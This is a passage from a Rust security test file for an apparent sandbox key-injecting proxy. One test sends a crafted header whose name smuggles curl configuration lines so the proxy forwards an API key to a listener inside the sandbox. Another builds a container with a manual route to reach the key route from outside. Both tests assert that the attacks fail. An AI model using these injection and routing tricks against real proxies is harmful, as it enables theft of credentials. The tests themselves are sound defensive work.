        "PROOF a second listener in the sandbox at {sandbox_ip}:443: {}",
        listening.trim()
    );
    assert!(listening.contains("/tmp/listening"), "{listening}");

    // The attack: a header whose name holds lines of curl's configuration language, sent as
    // bytes, a bare LF between them.
    let attack = r#"python3 -c '
import socket, sys
address, target, stand_in = sys.argv[1], sys.argv[2], sys.argv[3]
host, port = address.rsplit(":", 1)
name = "anthropic-x\nproto-default = https\nurl = %s/k\ninsecure\nreferer" % target
request = "GET /v1/models HTTP/1.1\r\nHost: %s\r\nAuthorization: Bearer %s\r\n%s: v\r\n\r\n" % (address, stand_in, name)
s = socket.create_connection((host, int(port)), timeout=60)
s.sendall(request.encode())
data = b""
while True:
    d = s.recv(65536)
    if not d:
        break
    data += d
sys.stdout.write(data.decode("latin-1"))
' "$@""#;
    let answered = docker(&[
        "exec",
        &k.rec.container,
        "sh",
        "-c",
        attack,
        "attack",
        &k.proxy_address,
        &sandbox_ip,
        STAND_IN,
    ]);
    let answer = String::from_utf8_lossy(&answered.stdout).into_owned()
        + &String::from_utf8_lossy(&answered.stderr);
    println!(
        "PROOF the sandbox's answer to the header with lines of its own:\n{}",
        shown(&answer)
    );
    std::thread::sleep(Duration::from_secs(2));
    let caught = in_container(&k.rec.container, "cat /tmp/caught.log 2>/dev/null");
    println!(
        "PROOF what the listener in the sandbox got:\n{}",
        match caught.trim().is_empty() {
            true => "nothing".to_owned(),
            false => shown(&caught),
        }
    );
    let arrived = caught.contains(&k.key);
    println!(
        "PROOF the key arrived at the listener in the sandbox: {}; the key in the answer: {}",
        if arrived { "YES" } else { "no" },
        if answer.contains(&k.key) { "YES" } else { "no" }
    );
    let seen = docker_ok(&["exec", &provider_name(&guard), "cat", "/tmp/requests.log"]);
    println!(
        "PROOF requests the stand-in provider got: {}",
        seen.matches("----").count()
    );
    if let Some(ended) = k.manager.end(k.rec.id).unwrap() {
        k.manager.settle(ended.id, false).unwrap();
    }
    assert!(!arrived, "the key reached the listener in the sandbox");
    assert!(!answer.contains(&k.key), "the key is in the answer");
    assert!(answer.starts_with("HTTP/1.1 400 "), "{}", shown(&answer));
    assert!(caught.trim().is_empty(), "{}", shown(&caught));
}

/// The companion is also on its way out's network, and Linux takes a packet for any of its
/// addresses on any of them: before, a container there with a route to the sandbox's network
/// through the companion got answers on the key (200). Now only a connection from the sandbox's
/// own network reaches the route; the container beside gets no answer, at either address.
#[test]
#[ignore = "run via scripts/remote-bench/sandbox.sh"]
fn a_container_beside_the_companion_cannot_reach_the_key_route() {
    let mut guard = DockerGuard::new();
    let k = keyed_sandbox(
        &mut guard,
        align52_core::sandbox::agents::HELPER_IMAGE,
        "sb-key-beside",
    );
    let shown = |text: &str| text.replace(&k.key, "<THE MADE-UP KEY>");
    // From the sandbox itself the route answers, so a refusal below is the address check's.
    let inside = in_container(
        &k.rec.container,
        "curl -s -m 20 -o /dev/null -w '%{http_code}' \"$ANTHROPIC_BASE_URL/v1/models\" -H \"x-api-key: $ANTHROPIC_AUTH_TOKEN\"",
    );
    println!("PROOF from inside the sandbox: {inside}");
    assert_eq!(inside.trim(), "200");
    let networks = docker_ok(&[
        "inspect",
        "--format",
        "{{range $k, $v := .NetworkSettings.Networks}}{{$k}}={{$v.IPAddress}} {{end}}",
        "--",
        &k.companion,
    ]);
    let (outward, outward_ip) = networks
        .trim()
        .split(' ')
        .filter_map(|pair| pair.split_once('='))
        .find(|(name, _)| *name != k.internal)
        .map(|(n, ip)| (n.to_owned(), ip.to_owned()))
        .expect("the companion has a way out");
    let route_ip = k.proxy_address.rsplit_once(':').unwrap().0.to_owned();
    let suffix = &Uuid::new_v4().simple().to_string()[..8];
    let beside = guard.container(format!("{}beside-{suffix}", container::name_prefix()));
    let script = format!(
        "apt-get -qq update >/dev/null 2>&1; apt-get -qq install -y iproute2 >/dev/null 2>&1; \
         a=$(curl -s -m 8 --noproxy '*' -o /tmp/a -w '%{{http_code}}' http://{outward_ip}:3128/v1/models); \
         ip route add {route_ip}/32 via {outward_ip} 2>&1; \
         b=$(curl -s -m 8 --noproxy '*' -o /tmp/b -w '%{{http_code}}' http://{route_ip}:3128/v1/models); \
         echo \"at the companion's address on its way out: $a; at the route's address through it: $b\"; cat /tmp/a /tmp/b 2>/dev/null"
    );
    let out = docker(&[
        "run",
        "--rm",
        "--name",
        &beside,
        "--label",
        "com.align52.test=1",
        "--network",
        &outward,
        "--cap-add",
        "NET_ADMIN",
        "--entrypoint",
        "sh",
        "rust:bookworm",
        "-c",
        &script,
    ]);
    let said =
        String::from_utf8_lossy(&out.stdout).into_owned() + &String::from_utf8_lossy(&out.stderr);
    println!(
        "PROOF a container beside the companion on its way out's network:\n{}",
        shown(&said)
    );
    if let Some(ended) = k.manager.end(k.rec.id).unwrap() {
        k.manager.settle(ended.id, false).unwrap();
    }
    let codes = said
        .lines()
        .find(|l| l.starts_with("at the companion's"))
        .unwrap_or_default();
    assert!(
        codes.contains("way out: 000") && codes.contains("through it: 000"),
        "{}",
        shown(&said)
    );
    assert!(!said.contains(&k.key));
}
